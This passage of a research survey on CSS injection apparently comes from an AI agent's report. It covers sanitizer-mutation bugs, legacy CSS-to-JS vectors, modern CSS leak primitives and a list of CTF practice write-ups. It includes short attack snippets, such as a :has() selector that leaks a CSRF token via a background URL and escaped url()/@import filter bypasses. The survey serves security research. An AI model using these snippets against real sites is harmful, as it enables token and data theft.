- **Defences listed by Heyes:** sandboxed iframes for untrusted content; avoid `data-*` unless audited for gadgets; strict character allow-lists for CSSOM-read names; block or proxy all image requests; block `data:` URLs; disallow `:has`, `:checked`, `:focus` and `:not` in mail CSS; remove `<select>` from allowed HTML.

### D3. Other serialization or mutation case: Google CTF 2024 "IN-THE-SHADOWS"
Huli, https://blog.huli.tw/2024/06/28/en/google-ctf-2024-writeup/. The filter regex ran on `cssText`. An escaped `@\0069mport` hidden inside a `@font-feature-values` name was **re-serialized** with the quotes removed, so a real `@import` appeared in the final text. Same class as the Fastmail bugs.

### D4. `@import` placement and conditions
- `@import` is only valid before all other rules (except `@charset` and `@layer` statements). Inside an `@media{}` or `@supports{}` block it is ignored (CSS Cascade spec; **I did not re-fetch the exact text: UNVERIFIED wording**).
- Conditional imports go in the **prelude** instead: `@import url(x) screen;` and `@import url(x) supports(display:grid);` (BCD `import.supports`: Chrome 122, Firefox 115, Safari 17.5).
- **Inference, confirmed only by Heyes' CSP block:** an *invalid* at-rule before `@import` (a malformed `@media ...;`) does not count as a preceding rule, so the `@import` still applies.

### D5. Classic attribute-context breaks
- Unquoted values copied into `style`/`url()` let `)` or `;` start new declarations (3590583).
- `bgcolor=}*{...` in a `<style>` sink (386334).
- In the Bench Press challenge the only server check was "no `</`".
- Jorian's x3CTF write-up used the `is=` attribute, which survives `removeAttribute`, to break out of a CSS `content:` string.

### D6. The specific reports asked about
- **H1 46072** (HackerOne program, danlec, filed 2015-02-01, disclosed 2015-02-03, High, **$5,000**). Title: "Vulnerability with the way `\` escaped characters in `<http://danlec.com>` style links are rendered". This was **markdown-escape HTML injection**, not CSS escape syntax: backslash-escaped `<`/`>` inside an autolink were emitted as raw HTML. Impact shown: arbitrary `<style>` and elements despite CSP, a whole-report clickable link for phishing, a link-redirect bypass, and script in IE11 (no CSP).
- **H1 745953** (Chaturbate, zhutyra, 2019-11-25, Low, has bounty, amount hidden). "Camo Image Proxy Bypass with CSS Escape Sequences": `background:u\72l(http://...)` was not rewritten to the camo proxy. The reporter said impact was limited to forced requests because CSP blocked the load.

---

## E. Legacy CSS-to-JS execution (history only)

| Vector | Engine | When it died | Source |
|---|---|---|---|
| `expression()` ("dynamic properties"), including comment-split `expr/**/ession` | IE5–IE7 and IE7-mode | **Not supported in IE8 Standards mode** ("Ending Expressions", IEBlog, Sylvain Galineau, 2008-10-16, per search results). **IE11: disabled for the Internet zone** in all modes | https://learn.microsoft.com/en-us/previous-versions/dn384049(v=vs.85) ("CSS expressions no longer supported for the Internet zone"); OWASP cheat sheet https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html |
| `behavior:url(x.htc)` (HTC) | IE5.5–IE9 | IE10 dropped legacy behaviours in standards mode (**UNVERIFIED exact version**; widely stated, not opened from MS docs) | OWASP cheat sheet (IE, needs a same-origin .htc) |
| `-moz-binding:url(...#xbl)` (XBL) | Gecko | XSS concern tracked as CVE-2006-0496 (https://bugzilla.mozilla.org/show_bug.cgi?id=324253). **Firefox 67 (May 2019): "restricted to chrome and UA-stylesheets"** (bug 1523712). XBL was later removed entirely | https://developer.mozilla.org/en-US/docs/Mozilla/Firefox/Releases/67 |
| `url(javascript:...)` in `background`, `list-style-image`, etc. | IE6-era (OWASP marks these "IE") | Dead in all modern engines: an image fetch never runs `javascript:` | OWASP cheat sheet |
| `-o-link` / `-o-link-source` | Opera Presto | `javascript:` blocked in Opera 11/12 (but `data:` worked); **gone at Opera 15 (2013), when Presto was replaced by Blink** | filedescriptor, "CSS: Cascading Style Scripting", https://blog.innerht.ml/cascading-style-scripting/ (returned HTTP 522 to me; facts from the search snippet, **UNVERIFIED direct read**) |

**Do any modern contexts still render legacy engines?**
- **Edge IE mode** (Trident/MSHTML) is supported **through at least the end of 2029**, with a year's notice before retirement. Sources: Microsoft Lifecycle FAQ https://learn.microsoft.com/en-us/lifecycle/faq/internet-explorer-microsoft-edge and message-center item MC1473151 (Sept 2026, via secondary coverage). Only sites an admin puts on the Enterprise Mode Site List (or that policy lets a user reload in IE mode) use it. Even then, **IE11 disables CSS expressions for the Internet zone**; Intranet or trusted-zone pages in a legacy document mode might still evaluate them (**UNVERIFIED, not tested**). An attacker cannot opt a page into IE mode. Bounty relevance is close to nil.
- **Win32 apps hosting the legacy `WebBrowser` control (MSHTML)** default to **IE7 Standards mode** unless they set `FEATURE_BROWSER_EMULATION` (Microsoft archived blog, https://learn.microsoft.com/en-us/archive/blogs/patricka/controlling-webbrowser-control-compatibility; I did not open it, statement from search results, **UNVERIFIED wording**). Thick clients that render untrusted HTML through MSHTML are the one realistic place where IE-era CSS behaviour may matter. Zone rules still apply.
- **Classic Outlook for Windows (2007 to classic M365)** renders mail with the **Word** HTML engine, which supports limited CSS, no `position`/`float`, and no script (secondary email-dev sources, for example https://www.thedotproduct.org/posts/email-client-rendering-engines-useful-information-for-testing-html-email-layouts.html, **not MS primary**). It is not a CSS-to-JS vector.
- **Electron and modern WebView2/Android WebView** are Chromium, so none of the above apply.

---

## F. Modern CSS features (2023–2026): new primitives?

BCD versions are first stable support (C = Chrome, F = Firefox, S = Safari). "Research" names the public use I found.

| Feature | Support | New leak / UI primitive? | Research |
|---|---|---|---|
| `:has()` | C105, F121, S15.4 | **Yes.** Style an ancestor or sibling based on a hidden input's value (`html:has(input[name=csrf][value^=a]){background:url(..)}`). It removes the "hidden inputs can't fetch backgrounds" limit and is the condition for frame counting and crash oracles | Jorian Woltjer CSS page; HackTricks; DiceCTF 2024 another-csp |
| `@container` size queries | C105, F110, S16 | **Yes.** A cross-browser **width/height oracle** that replaces `::-webkit-scrollbar` | fontleak (2025); Styled to Steal (CCS'25) |
| `@container style(--x:..)` | C111, F151, S18 | **Yes.** Branching on custom properties, which lets animations drive state machines | Gerste, Bench Press 2024 |
| `if()` | C137 only (F/S: no) | **Yes.** Conditionals inside a single `style=` attribute | Heyes, Inline Style Exfiltration 2025 |
| `attr()` typed / `type()` | `type()`: C133, F155, S preview; raw-string C136 | **Yes, with `if()`.** Read the same element's attribute into a variable or URL decision | Heyes 2025 |
| `@property` | C85, F128, S16.4 | **Yes (enabler).** Typed, animatable numbers make arithmetic on measured sizes possible | Bench Press |
| Scroll-driven animations (`animation-timeline`, `view-timeline`, `timeline-scope`) | C115/116, F159, S26 | **Yes.** Measure element height or width as a number | Bench Press (from Temani Afif's technique) |
| `descent-override` (font metrics) | C87, F89, S preview | **Yes.** Per-character heights from local fonts, no download | Bench Press; Heyes digit counting 2026 |
| `@scope` | C118, F146, S26.4 | **Defence side.** Fastmail wraps message CSS in it. The mutation still escaped because the escape happened at serialization, before scoping | Heyes 2026 |
| Nesting (`&`) | C120 (112 partial), F117, S17.2 | **Payload-size reducer** (nested `&[href*=..]` blocks). Some sanitizers may not parse nested rules (**UNVERIFIED**) | Heyes 2026 (Medium token) |
| `@starting-style` | C117, F129, S17.5 | **Crash oracle** in a Chromium bug (with `::first-letter`). No standing leak primitive | Jorian (issues.chromium.org/435225409) |
| Anchor positioning | `anchor-name` C125, F147, S26 | **Possible UI primitive:** tether an overlay exactly onto a trusted control. **No published security research found: UNVERIFIED** | none found |
| `:user-invalid` | C119, F88, S16.5 | Possible 1-bit "user typed an invalid value" signal. **No research found** | none |
| `:autofill` | C110, F86 partial, S15 | Possible "browser autofilled this field" signal. Values are not exposed to selectors. **No research found** | none |
| `:placeholder-shown` | C47, F51, S9 | 1-bit "field empty vs non-empty" on live input (it tracks the value property, unlike `[value$=]`). **No research found** | none |
| `:popover-open`, `interestfor`, `<selectedcontent>`, `appearance:base-select` | `:popover-open` C114, F125, S17. `interest-target` C142. `selectedcontent` C135, S27 | **Yes (2026).** Heyes' "future attacks": keystroke capture through `<select>` mechanics (HTML-only, lazy image inside `<selectedcontent>`; real-time chaining with `interestfor`). Chrome-only primitives | Heyes 2026 (details at source) |
| `field-sizing:content` | C123, F152, S26.2 | Possible: an input's width follows typed-value length, and a container query could read that width, giving a **length leak** of live input. **Not tested, no research found: UNVERIFIED** | none |
| View transitions | same-document C111+; `@view-transition` C126, S18.2 | No leak primitive found; cross-document transitions are same-origin only (**UNVERIFIED**) | none |
| `content-visibility` | C85, F125, S18 | No research found | none |
| `image-set()` | C113, F89, S17 | **Request sink that bypasses `url(`-only filters** (string argument); used in the Gmail proxy bypass | Heyes 2026 |

Related computational work: Lyra Rebane's "CSS CPU" is credited by Heyes. **URL not fetched: UNVERIFIED.**

---

## G. CTF challenges with public write-ups (practice labs)

| # | CTF / year | Challenge | Technique required | Write-up |
|---|---|---|---|---|
| 1 | Hack.lu CTF 2024 | **Bench Press** | Fontless, single-stylesheet **text-node** leak from `<script>` under `default-src 'none'` + `img-src` only (scroll-timeline height measurement, descent-override, `::first-line`, paused-animation URL selection) | https://blog.pspaul.de/posts/bench-press-leaking-text-nodes-with-css/ |
| 2 | 0CTF/TCTF 2023 | **newdiary** (14 solves) | One-shot leak of a 32-char nonce with `*=` trigram selectors, server-side stitching, CSS hosted on unpkg | https://waituck.sg/2023/12/11/0ctf-2023-newdiary-writeup.html ; Huli https://blog.huli.tw/2023/12/11/en/0ctf-2023-writeup/ |
| 3 | DiceCTF 2024 Quals | **another-csp** (16 solves) | No network at all: CSS **crash or slow-render timing oracle** with `:has()` | https://blog.huli.tw/2024/02/12/en/dicectf-2024-writeup/ |
| 4 | x3CTF (2025, **year inferred from "1 year ago" on the page: UNVERIFIED**) | **blogdog** | `img-src 'none'`, strict DOMPurify: renderer-crash XS-leak via same-site process sharing, `is=` attribute breakout | https://jorianwoltjer.com/blog/p/ctf/x3ctf-blogdog-new-css-injection-xs-leak |
| 5 | Google CTF 2024 | **IN-THE-SHADOWS** (5 solves) | CSS **re-serialization mutation** smuggling `@import` past a cssText regex, `:host-context()`, lazy-image exfil | https://blog.huli.tw/2024/06/28/en/google-ctf-2024-writeup/ |
| 6 | corCTF 2022 | **modernblog** | DOM clobbering React Router to render another route, then attribute-selector leak of a link href | https://blog.huli.tw/2022/08/21/en/corctf-2022-modern-blog-writeup/ |
| 7 | corCTF 2023 | **leakynote** (3 solves) | XS-leak: font `src` lists that hammer a search endpoint (network congestion / CSS cache timing) | https://blog.huli.tw/2023/09/02/en/corctf-sekaictf-2023-writeup/ |
| 8 | SECCON CTF 2023 Finals | **DOMLeakify** | CSS injection limited to **style attributes** | https://blog.arkark.dev/2023/12/28/seccon-finals/#web-domleakify |
| 9 | ASIS CTF Quals 2025 | **pure-leak** | Force **quirks mode** (PHP warnings before the doctype) so CSS loads, then CSS exfil | https://blog.arkark.dev/2025/09/08/asisctf-quals |
| 10 | justCTF 2022 | **Ninja** | Charset leak attempts with default fonts; documents what *doesn't* work (cache timing, hiding elements) | https://blog.huli.tw/2022/06/14/en/justctf-2022-writeup/#ninja1-solves |
| 11 | justCTF 2024 teaser | **Another Another CSP** | Conditional styles plus frame/named-property counting or crash for a one-shot leak (**details UNVERIFIED**; gist fetch failed) | https://gist.github.com/terjanq/3e866293610aa6c5629df4353e5d87d9 ; https://ctftime.org/writeup/39197 |
| 12 | SECCON CTF 14 Finals (2026-03) | **Shadow CSS** | "Firefox link behaviour with CSS" per the author's repo index (**details UNVERIFIED**) | https://github.com/arkark/my-ctf-challenges (path `challenges/202603_SECCON_CTF_14_Finals/web/shadow-css`) |
| 13 | bi0sCTF 2022 | **Emo-Locker** | Selector tricks (`:empty`, `aria-label`) for exfil | https://github.com/b14d35/CTF-Writeups/tree/master/bi0sCTF%202022/Emo-Locker |
| 14 | Insomnihack 2018 | (CSS leak task) | Iframe-reload driven attribute leak (Pepe Vila's server/iframe PoC) | https://gist.github.com/cgvwzq/f7c55222fbde44fc686b17f745d0e1aa (challenge name **UNVERIFIED**) |
| 15 | LINE CTF 2022 | (CSS/XS-leak task) | CSS / XS-leak (**challenge name and technique UNVERIFIED**; cited by HackTricks) | https://gist.github.com/jorgectf/993d02bdadb5313f48cf1dc92a7af87e |

Not found or not confirmed as CSS-injection tasks: PlaidCTF, Pwn2Win, idekCTF, HITCON. No qualifying write-up was verified for these, so they are omitted rather than guessed.

**Suggested lab order:** 6 (modernblog: attribute basics + routing) → 2 (newdiary: one-shot `*=`) → 8 (style-attribute-only) → 5 (serialization mutation) → 9 (quirks mode) → 1 (text node, fontless) → 3/4 (no-network crash oracles).

---

## Source index (primary, by section)
- A: mksben 2015 unicode-range; sekurak 2017 ligatures; mksben 2021 SVG font; adragos.ro/fontleak + github.com/adrgs/fontleak; blog.pspaul.de Bench Press; CCS'25 Styled to Steal + github.com/cispa/stylemail; portswigger.net/research/{inline-style-exfiltration, smashing-the-token-limit, css-the-bomb-inside-your-inbox}; vwzq.net 2019 slides; SECFORCE STTF post.
- B: dbaron.org/mozilla/visited-privacy; Stone 2013 whitepaper; Smith et al. WOOT'18; developer.chrome.com/blog/visited-links; xsleaks.dev (css-tricks, STTF, frame-counting); Jorian x3CTF; Huli DiceCTF 2024.
- C/D: hackerone.com/reports/{3590586, 3590583, 3443563, 679969, 587727, 500436, 46072, 386334, 1245165, 758002, 745953, 1409788} (read from the local corpus); w3.org/TR/css-syntax-3; Heyes 2026.
- E: learn.microsoft.com dn384049 (IE11 changes); OWASP XSS Filter Evasion cheat sheet; MDN Firefox 67 notes; Microsoft Lifecycle FAQ.
- F: MDN BCD 8.1.8 data.json.
